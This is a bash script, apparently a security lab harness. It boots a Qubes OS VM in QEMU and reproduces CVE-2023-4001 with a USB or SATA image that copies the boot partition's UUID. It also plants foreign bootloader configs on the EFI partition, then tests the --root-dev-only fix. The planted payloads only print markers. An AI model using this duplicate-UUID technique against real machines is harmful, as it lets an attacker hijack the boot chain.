#!/bin/bash
set -u
W=/srv/qubes-lab/runs/completion-20261212/EXP-U42/scratch
VM=$W/vm
L=$W/logs
BOOT_UUID="05d5e15e-8fac-445b-9830-5307c9c2d963"

stop_vm() {
  if [ -f "$VM/qemu.pid" ] && kill -0 "$(cat "$VM/qemu.pid")" 2>/dev/null; then
    python3 "$W/bin/u42-qmp.py" "$VM/qmp.sock" quit >/dev/null 2>&1 || kill "$(cat "$VM/qemu.pid")" 2>/dev/null || true
    for _ in $(seq 1 20); do kill -0 "$(cat "$VM/qemu.pid")" 2>/dev/null || break; sleep 1; done
  fi
}
wait_off() {
  for _ in $(seq 1 60); do kill -0 "$(cat "$VM/qemu.pid" 2>/dev/null || echo 999999)" 2>/dev/null || break; sleep 1; done
  stop_vm
}

echo "=== Building CVE-2023-4001 duplicate-UUID USB/SATA image + raw unformatted USB image ==="
mkdir -p "$W/build/dup-boot/grub2"
cat > "$W/build/dup-boot/grub2/grub.cfg" <<'GCFG'
echo "=================================================="
echo "U42_CVE_2023_4001_DUP_UUID_GRUBCFG_HIJACKED"
echo "root=$root prefix=$prefix cmdpath=$cmdpath"
echo "=================================================="
sleep 3
halt
GCFG
rm -f "$W/build/dup-part.ext4" "$W/build/dup-uuid-disk.img" "$W/build/usb-raw-nouuid.img"
mke2fs -q -t ext4 -O ^metadata_csum_seed,^orphan_file -U "$BOOT_UUID" -L DUP_BOOT -d "$W/build/dup-boot" -F "$W/build/dup-part.ext4" 32M
dd if=/dev/zero of="$W/build/dup-uuid-disk.img" bs=1M count=35 status=none
printf 'label: gpt\nstart=2048, size=65536, type=0FC63DAF-8483-4772-8E79-3D69D8477DE4\n' | sfdisk -q "$W/build/dup-uuid-disk.img"
dd if="$W/build/dup-part.ext4" of="$W/build/dup-uuid-disk.img" bs=512 seek=2048 conv=notrunc status=none
rm -f "$W/build/dup-part.ext4"
dd if=/dev/zero of="$W/build/usb-raw-nouuid.img" bs=1M count=16 status=none

boot_with_usb() {
  local usb_img="$1"
  local sata_img="$2"
  local vars_file="$3"
  stop_vm
  rm -f "$VM/qmp.sock" "$VM/hvc1.sock" "$VM/vnc.sock" "$VM/qemu.pid"
  [ -f "$VM/com1.log" ] && mv -f "$VM/com1.log" "$VM/com1.prev.log"
  extra=()
  if [ -n "$usb_img" ]; then
    extra+=(-device qemu-xhci,id=xhci -drive file="$usb_img",format=raw,snapshot=on,if=none,id=usb0 -device usb-storage,bus=xhci.0,drive=usb0)
  fi
  if [ -n "$sata_img" ]; then
    extra+=(-drive file="$sata_img",format=raw,snapshot=on,if=none,id=sata0 -device ide-hd,bus=ide.0,drive=sata0)
  fi
  qemu-system-x86_64 -name "qubes-u42" \
    -machine q35,kernel-irqchip=split,accel=kvm,mem-merge=on -cpu host,+vmx,+invtsc \
    -smp 4 -m 6144 -global ICH9-LPC.disable_s3=1 \
    -drive if=pflash,format=raw,unit=0,readonly=on,file=/usr/share/OVMF/OVMF_CODE_4M.fd \
    -drive if=pflash,format=raw,unit=1,file="$vars_file" \
    -drive file="$VM/u42.qcow2",format=qcow2,if=none,id=nvme0,cache=writeback,discard=unmap -device nvme,serial=u42nvme,drive=nvme0 \
    "${extra[@]}" \
    -net none -device virtio-serial-pci \
    -chardev socket,id=hvc1,path="$VM/hvc1.sock",server=on,wait=off -device virtconsole,chardev=hvc1,name=hvc1 \
    -serial file:"$VM/com1.log" -qmp unix:"$VM/qmp.sock",server=on,wait=off -vnc unix:"$VM/vnc.sock" \
    -display none -no-reboot -pidfile "$VM/qemu.pid" -daemonize
}

echo "=== 14A: Plant foreign files on ESP (EFI/BOOT/grub.cfg, EFI/qubes/xen.cfg, loader/entries.srel, EFI/systemd/systemd-bootx64.efi) ==="
stop_vm
cp "$VM/u42-ready2.qcow2" "$VM/u42.qcow2"
cp "$VM/OVMF_VARS_4M.ready2.fd" "$VM/OVMF_VARS_4M.fd"
WORK=$W S3=off SECBOOT=0 TESTDISK=0 EXTRA_DISK=$W/build/rpms.img LAB_MEM=6144 LAB_SMP=4 bash "$W/bin/u42-boot-disk.sh"
python3 "$W/bin/u42-unlock.py" "$VM" 240; echo "ESP_PREP_RC=$?"
python3 "$W/bin/u42-d0.py" "$VM" 240 - <<'DOM0'
set -eu
cat > /boot/efi/EFI/BOOT/grub.cfg <<'EOF'
echo "U42_FOREIGN_EFI_BOOT_GRUB_CFG_EXECUTED fw_path=$fw_path prefix=$prefix"
sleep 3
configfile /EFI/qubes/grub.cfg
EOF
cat > /boot/efi/EFI/qubes/xen.cfg <<'EOF'
[global]
default=foreign-os

[foreign-os]
options=console=none
kernel=vmlinuz-foreign
ramdisk=initramfs-foreign.img
EOF
mkdir -p /boot/efi/loader/entries /boot/efi/EFI/systemd
printf 'type1\n' > /boot/efi/loader/entries.srel
printf 'title Foreign OS\nlinux /vmlinuz-foreign\n' > /boot/efi/loader/entries/other-os.conf
printf '#### LoaderInfo: systemd-boot 255.0 ####\n' > /boot/efi/EFI/systemd/systemd-bootx64.efi

echo "=== Post-boot ESP parser 1: bootctl --no-variables --graceful update ==="
bootctl --no-variables --graceful update 2>&1; echo "BOOTCTL_UPDATE_RC=$?"
bootctl status 2>&1 | head -35 || true

echo "=== Post-boot ESP parser 2: kernel-install & RPM install with foreign xen.cfg + loader/entries.srel on ESP ==="
mkdir -p /mnt/rpms
mount -o ro LABEL=U42_RPMS /mnt/rpms
rpm -Uvh /mnt/rpms/qubes-core-dom0-linux-4.3.26-1.fc41.x86_64.rpm /mnt/rpms/qubes-core-dom0-linux-kernel-install-4.3.26-1.fc41.x86_64.rpm
echo "--- kernel-install inspect with entries.srel present ---"
kernel-install inspect 2>&1 || true
echo "--- installing kernel-6.18.66-2 with foreign xen.cfg + entries.srel on ESP ---"
rpm -ivh /mnt/rpms/kernel-modules-6.18.66-2.qubes.fc41.x86_64.rpm /mnt/rpms/kernel-6.18.66-2.qubes.fc41.x86_64.rpm
echo "--- ESP contents AFTER kernel update ---"
find /boot/efi -maxdepth 4 -ls
echo "--- /boot/efi/EFI/qubes/xen.cfg AFTER kernel update ---"
cat /boot/efi/EFI/qubes/xen.cfg
echo "--- /boot/efi/loader AFTER kernel update ---"
ls -laR /boot/efi/loader 2>&1 || true
echo "--- /boot/efi/EFI/qubes/grub.cfg AFTER kernel update ---"
cat /boot/efi/EFI/qubes/grub.cfg
echo "=== Post-boot ESP parser 3: fwupd / 35_fwupd ==="
ls -la /var/lib/fwupd 2>&1 || true
/etc/grub.d/35_fwupd 2>&1; echo "FWUPD_GRUB_RC=$?"
umount /mnt/rpms
sync
(sleep 1; systemctl poweroff) >/dev/null 2>&1 &
DOM0
wait_off

echo "=== 14B: Boot with NVRAM Boot0005 (Qubes OS -> \EFI\qubes\grubx64.efi) with foreign /EFI/BOOT/grub.cfg present ==="
WORK=$W S3=off SECBOOT=0 TESTDISK=0 LAB_MEM=6144 LAB_SMP=4 bash "$W/bin/u42-boot-disk.sh"
sleep 18
cp "$VM/com1.log" "$L/14b-foreign-esp-nvram-boot-com1.log"
tr -d '\r' < "$VM/com1.log" | grep -aE 'BdsDxe|U42_FOREIGN|Loading Xen|Welcome to GRUB' | head -15
stop_vm

echo "=== 14C: Boot with FRESH NVRAM (fallback \EFI\BOOT\BOOTX64.EFI) with foreign /EFI/BOOT/grub.cfg present ==="
cp /usr/share/OVMF/OVMF_VARS_4M.fd "$VM/OVMF_VARS_4M.reset.fd"
WORK=$W S3=off SECBOOT=0 TESTDISK=0 VARS_FILE=$VM/OVMF_VARS_4M.reset.fd LAB_MEM=6144 LAB_SMP=4 bash "$W/bin/u42-boot-disk.sh"
sleep 18
cp "$VM/com1.log" "$L/14c-foreign-esp-fallback-boot-com1.log"
tr -d '\r' < "$VM/com1.log" | grep -aE 'BdsDxe|U42_FOREIGN|Loading Xen|Welcome to GRUB' | head -15
stop_vm

echo "=== 15A: CVE-2023-4001 BEFORE (stock R4.3.2 UEFI stub WITHOUT --root-dev-only) + USB dup-UUID ==="
cp "$VM/u42-ready2.qcow2" "$VM/u42.qcow2"
cp "$VM/OVMF_VARS_4M.ready2.fd" "$VM/OVMF_VARS_4M.fd"
boot_with_usb "$W/build/dup-uuid-disk.img" "" "$VM/OVMF_VARS_4M.fd"
sleep 20
cp "$VM/com1.log" "$L/15a-cve2023-4001-before-usb-com1.log"
tr -d '\r' < "$VM/com1.log" | grep -aE 'BdsDxe|U42_CVE_2023_4001|Duplicated|root=|Loading Xen|Welcome to GRUB' | head -15
stop_vm

echo "=== 15B: CVE-2023-4001 BEFORE (stock stub WITHOUT --root-dev-only) + SATA dup-UUID (enumerates as hd0 before NVMe!) ==="
boot_with_usb "" "$W/build/dup-uuid-disk.img" "$VM/OVMF_VARS_4M.fd"
sleep 20
cp "$VM/com1.log" "$L/15b-cve2023-4001-before-sata-com1.log"
tr -d '\r' < "$VM/com1.log" | grep -aE 'BdsDxe|U42_CVE_2023_4001|Duplicated|root=|Loading Xen|Welcome to GRUB' | head -15
stop_vm

echo "=== 15C: Add --root-dev-only to /boot/efi/EFI/qubes/grub.cfg (matching qubes-grub2 fb08091) and test USB dup-UUID + SATA dup-UUID + raw unformatted USB (0279 NULL-deref probe) ==="
WORK=$W S3=off SECBOOT=0 TESTDISK=0 LAB_MEM=6144 LAB_SMP=4 bash "$W/bin/u42-boot-disk.sh"
python3 "$W/bin/u42-unlock.py" "$VM" 240; echo "RDO_PREP_RC=$?"
python3 "$W/bin/u42-d0.py" "$VM" 60 - <<'DOM0'
set -eu
sed -i 's/^search --no-floppy --fs-uuid/search --no-floppy --root-dev-only --fs-uuid/' /boot/efi/EFI/qubes/grub.cfg
cat /boot/efi/EFI/qubes/grub.cfg
sync
(sleep 1; systemctl poweroff) >/dev/null 2>&1 &
DOM0
wait_off

echo "--- 15C-1: AFTER (--root-dev-only) + USB dup-UUID ---"
boot_with_usb "$W/build/dup-uuid-disk.img" "" "$VM/OVMF_VARS_4M.fd"
sleep 25
cp "$VM/com1.log" "$L/15c1-cve2023-4001-after-usb-com1.log"
tr -d '\r' < "$VM/com1.log" | grep -aE 'BdsDxe|U42_CVE_2023_4001|Duplicated|root=|Loading Xen|Welcome to GRUB|Exception|Synchronous' | head -20
stop_vm

echo "--- 15C-2: AFTER (--root-dev-only) + SATA dup-UUID ---"
boot_with_usb "" "$W/build/dup-uuid-disk.img" "$VM/OVMF_VARS_4M.fd"
sleep 20
cp "$VM/com1.log" "$L/15c2-cve2023-4001-after-sata-com1.log"
tr -d '\r' < "$VM/com1.log" | grep -aE 'BdsDxe|U42_CVE_2023_4001|Duplicated|root=|Loading Xen|Welcome to GRUB' | head -15
stop_vm

echo "--- 15C-3: AFTER (--root-dev-only) + RAW unformatted USB (0279 NULL-deref probe) ---"
boot_with_usb "$W/build/usb-raw-nouuid.img" "" "$VM/OVMF_VARS_4M.fd"
sleep 20
cp "$VM/com1.log" "$L/15c3-0279-raw-usb-com1.log"
tr -d '\r' < "$VM/com1.log" | grep -aE 'BdsDxe|Duplicated|Loading Xen|Welcome to GRUB|Exception|Page Fault|error' | head -20
stop_vm

echo "WAVE5_DONE"
